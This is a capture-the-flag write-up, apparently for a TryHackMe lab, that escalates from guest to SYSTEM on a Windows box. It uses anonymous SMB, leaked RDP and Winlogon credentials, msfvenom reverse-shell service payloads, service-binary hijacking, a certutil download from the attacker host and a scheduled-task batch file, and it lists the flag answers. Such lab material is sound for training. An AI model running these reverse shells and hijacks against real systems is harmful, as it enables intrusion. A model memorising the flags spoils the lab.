# Jr.Pen 13.7. Windows Jump

A routine vulnerability scan flagged a Windows machine on the internal network; nothing alarming on the surface, just a standard workstation left behind after a round of layoffs. IT never cleaned it up properly. Your job is to find out how badly. Your objective is to escalate from guest access all the way through:

`guest`->`thmuser`->`notadmin`->`svcadmin`->`SYSTEM`

```jsx
root@ip-10-113-91-32:~# rustscan -a 10.113.141.34
```

Applied RustScan to scan all open TCP ports on the target IP (10.113.141.34). (-a --addresses) specifies the target IP address or hostname to scan. )

<img width="571" height="301" alt="image" src="https://github.com/user-attachments/assets/32d32025-33b8-44d8-8bf0-2cfd9a30ae72" />


```jsx
root@ip-10-113-91-32:~# smbclient -L [//10.113.141.34](https://10.113.141.34/) -N
```

Used the `smbclient` command to check all open public network shares, printers, and domains on 10.113.141.34 without prompting for a password. (-N - **login** with No password. -L **List** all available shares)

<img width="491" height="152" alt="image 1" src="https://github.com/user-attachments/assets/669cfdd3-f388-4280-bdc2-bd2b619d219c" />


```jsx
root@ip-10-113-91-32:~# smbclient  [//10.113.141.34/Public](https://10.113.141.34/Public) -N
```

<img width="591" height="316" alt="image 2" src="https://github.com/user-attachments/assets/2d2d8a8f-00e7-4fc2-a963-cd1060b82c36" />


**Answer the questions belows**

> What are the contents of `flag1.txt`?
> 

THM{5mb_cr3d5_1n_th3_5h4r3}

```jsx
root@ip-10-113-91-32:~# xfreerdp /v:10.113.141.34 /u:thmuser /p:'Password1!' /cert:ignore +clipboard /dynamic-resolution /drive:share,/share 
```

Established a Remote Desktop Protocol (RDP) session with 10.113.141.34 as user `thmuser`.

<img width="382" height="190" alt="image 3" src="https://github.com/user-attachments/assets/1e7544bc-811f-4105-97be-f551c352f4f6" />

<img width="382" height="104" alt="image 4" src="https://github.com/user-attachments/assets/e161349d-f9be-4ffc-89b8-c425e48430e1" />

<img width="385" height="22" alt="image 5" src="https://github.com/user-attachments/assets/7893cac1-4391-47f4-a428-2ce9c5a3e426" />


> What are the contents of `flag2.txt`?
> 

THM{w1nl0g0n_cr3ds_3xp0s3d}

Executed a Windows Command Prompt query to retrieve the Winlogon registry key settings, a check often performed by security analysts to find auto-logon credentials (such as DefaultUserName and DefaultPassword) or malicious persistence mechanisms (such as modified Userinit or Shell paths).

```jsx
reg query “HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon”
```

<img width="517" height="116" alt="image 6" src="https://github.com/user-attachments/assets/e5116414-c3ee-4332-ab92-edba0b2bf7de" />


Executed a Windows command to open a new Command Prompt window under the privileges of the specified user (`notadmin` in the `privesc` domain/computer)

runas /user:privesc\notadmin cmd.exe

Switched to the new PowerShell session initiated by the command above.

<img width="524" height="437" alt="image 7" src="https://github.com/user-attachments/assets/f4a7d1e6-f632-4f47-9193-a4982b193fba" />


> What are the contents of `flag3.txt`?
> 

THM{s3rv1c3_b1n4ry_h1j4ck3d}

Enumerated running Windows services to identify targets for privilege escalation. svc.exe is a generic executable name often used to run custom Windows services, manage background processes.

```jsx
C:\Windows\system32>mic service get name,pathname,startname | findstr /i “svcadmin”
```

<img width="541" height="61" alt="image 8" src="https://github.com/user-attachments/assets/26882ab5-12d9-45b5-832e-22abb4a97779" />


Replaced `svc.exe` with a custom executable to hijack the service execution and spawn a reverse shell.


<img width="646" height="111" alt="image 9" src="https://github.com/user-attachments/assets/9e07f623-4902-4a3a-b493-77976d5b7d7b" />


I set up a Netcat listener on port 4444 wrapped in `rlwrap` to provide line editing, command history, and tab completion for an incoming reverse shell. also created mkdir to share folder in other tab. 

```jsx
root@ip-10-113-91-32:~/share# msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.113.91.32 LPORT=4444 -f exe-service -o svc.exe
```

Generated an executable service payload (`svc.exe`) that, when executed, connects back to `10.113.91.32` on port `4444` to deliver a standard 64-bit Windows reverse shell.

```jsx
C:\Windows\system32>copy \\TSCLIENT\_share\svc.exe C:\Windows\THMSVC\svc.exe       
```

Copied the `svc.exe` binary from an RDP-redirected folder (`\\TSCLIENT\_share`) to a target system directory (`C:\Windows\THMSVC\svc.exe`).

<img width="502" height="60" alt="image 10" src="https://github.com/user-attachments/assets/54ba589f-9b87-4433-b26b-5c571956cad0" />


Got reverse shell then get flags

<img width="494" height="454" alt="image 12" src="https://github.com/user-attachments/assets/724fe39c-2df9-4f54-8ffe-5985d3900b41" />


> What are the contents of `flag4.txt`?
> 

THM{t4sk_wr1t3_t0_SYST3M}

From reverseshell 

<img width="476" height="160" alt="image 13" src="https://github.com/user-attachments/assets/3ae261ba-2949-4643-ace9-ca1800d61426" />

<img width="476" height="145" alt="image 14" src="https://github.com/user-attachments/assets/71d1e117-cc5e-4cf8-b417-e481c416e70f" />


Now created another msfvenom from port 5555

```jsx
root@ip-10-113-91-32:~/share# msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.113.91.32 LPORT=5555 -f exe-service -o svc.exe
```

<img width="647" height="112" alt="image 15" src="https://github.com/user-attachments/assets/3cebd8e3-5c4c-439f-8d7d-e7aea0563d72" />


Used `certutil` to copy the shell binary to the task directory."

```jsx
certutil -urlcache -split -f [http://10.113.91.32:8000](http://10.113.91.32:8000)/shell.exe C:\Windows\Tasks\shell.exe
```

```jsx
cmd /c “echo C:\Windows\Tasks\shell.exe > C:\Windows\Tasks\cleanup.bat”
```

Created a batch script (`cleanup.bat`) containing a single line (`C:\Windows\Tasks\shell.exe`), often used to trigger a malicious executable when a scheduled task or service runs the batch file.

<img width="323" height="65" alt="image 16" src="https://github.com/user-attachments/assets/1a105391-56c1-4c2b-af19-7538ae7f3c74" />

<img width="440" height="252" alt="image 17" src="https://github.com/user-attachments/assets/472561da-4337-4fce-a9e9-57b9582b1576" />

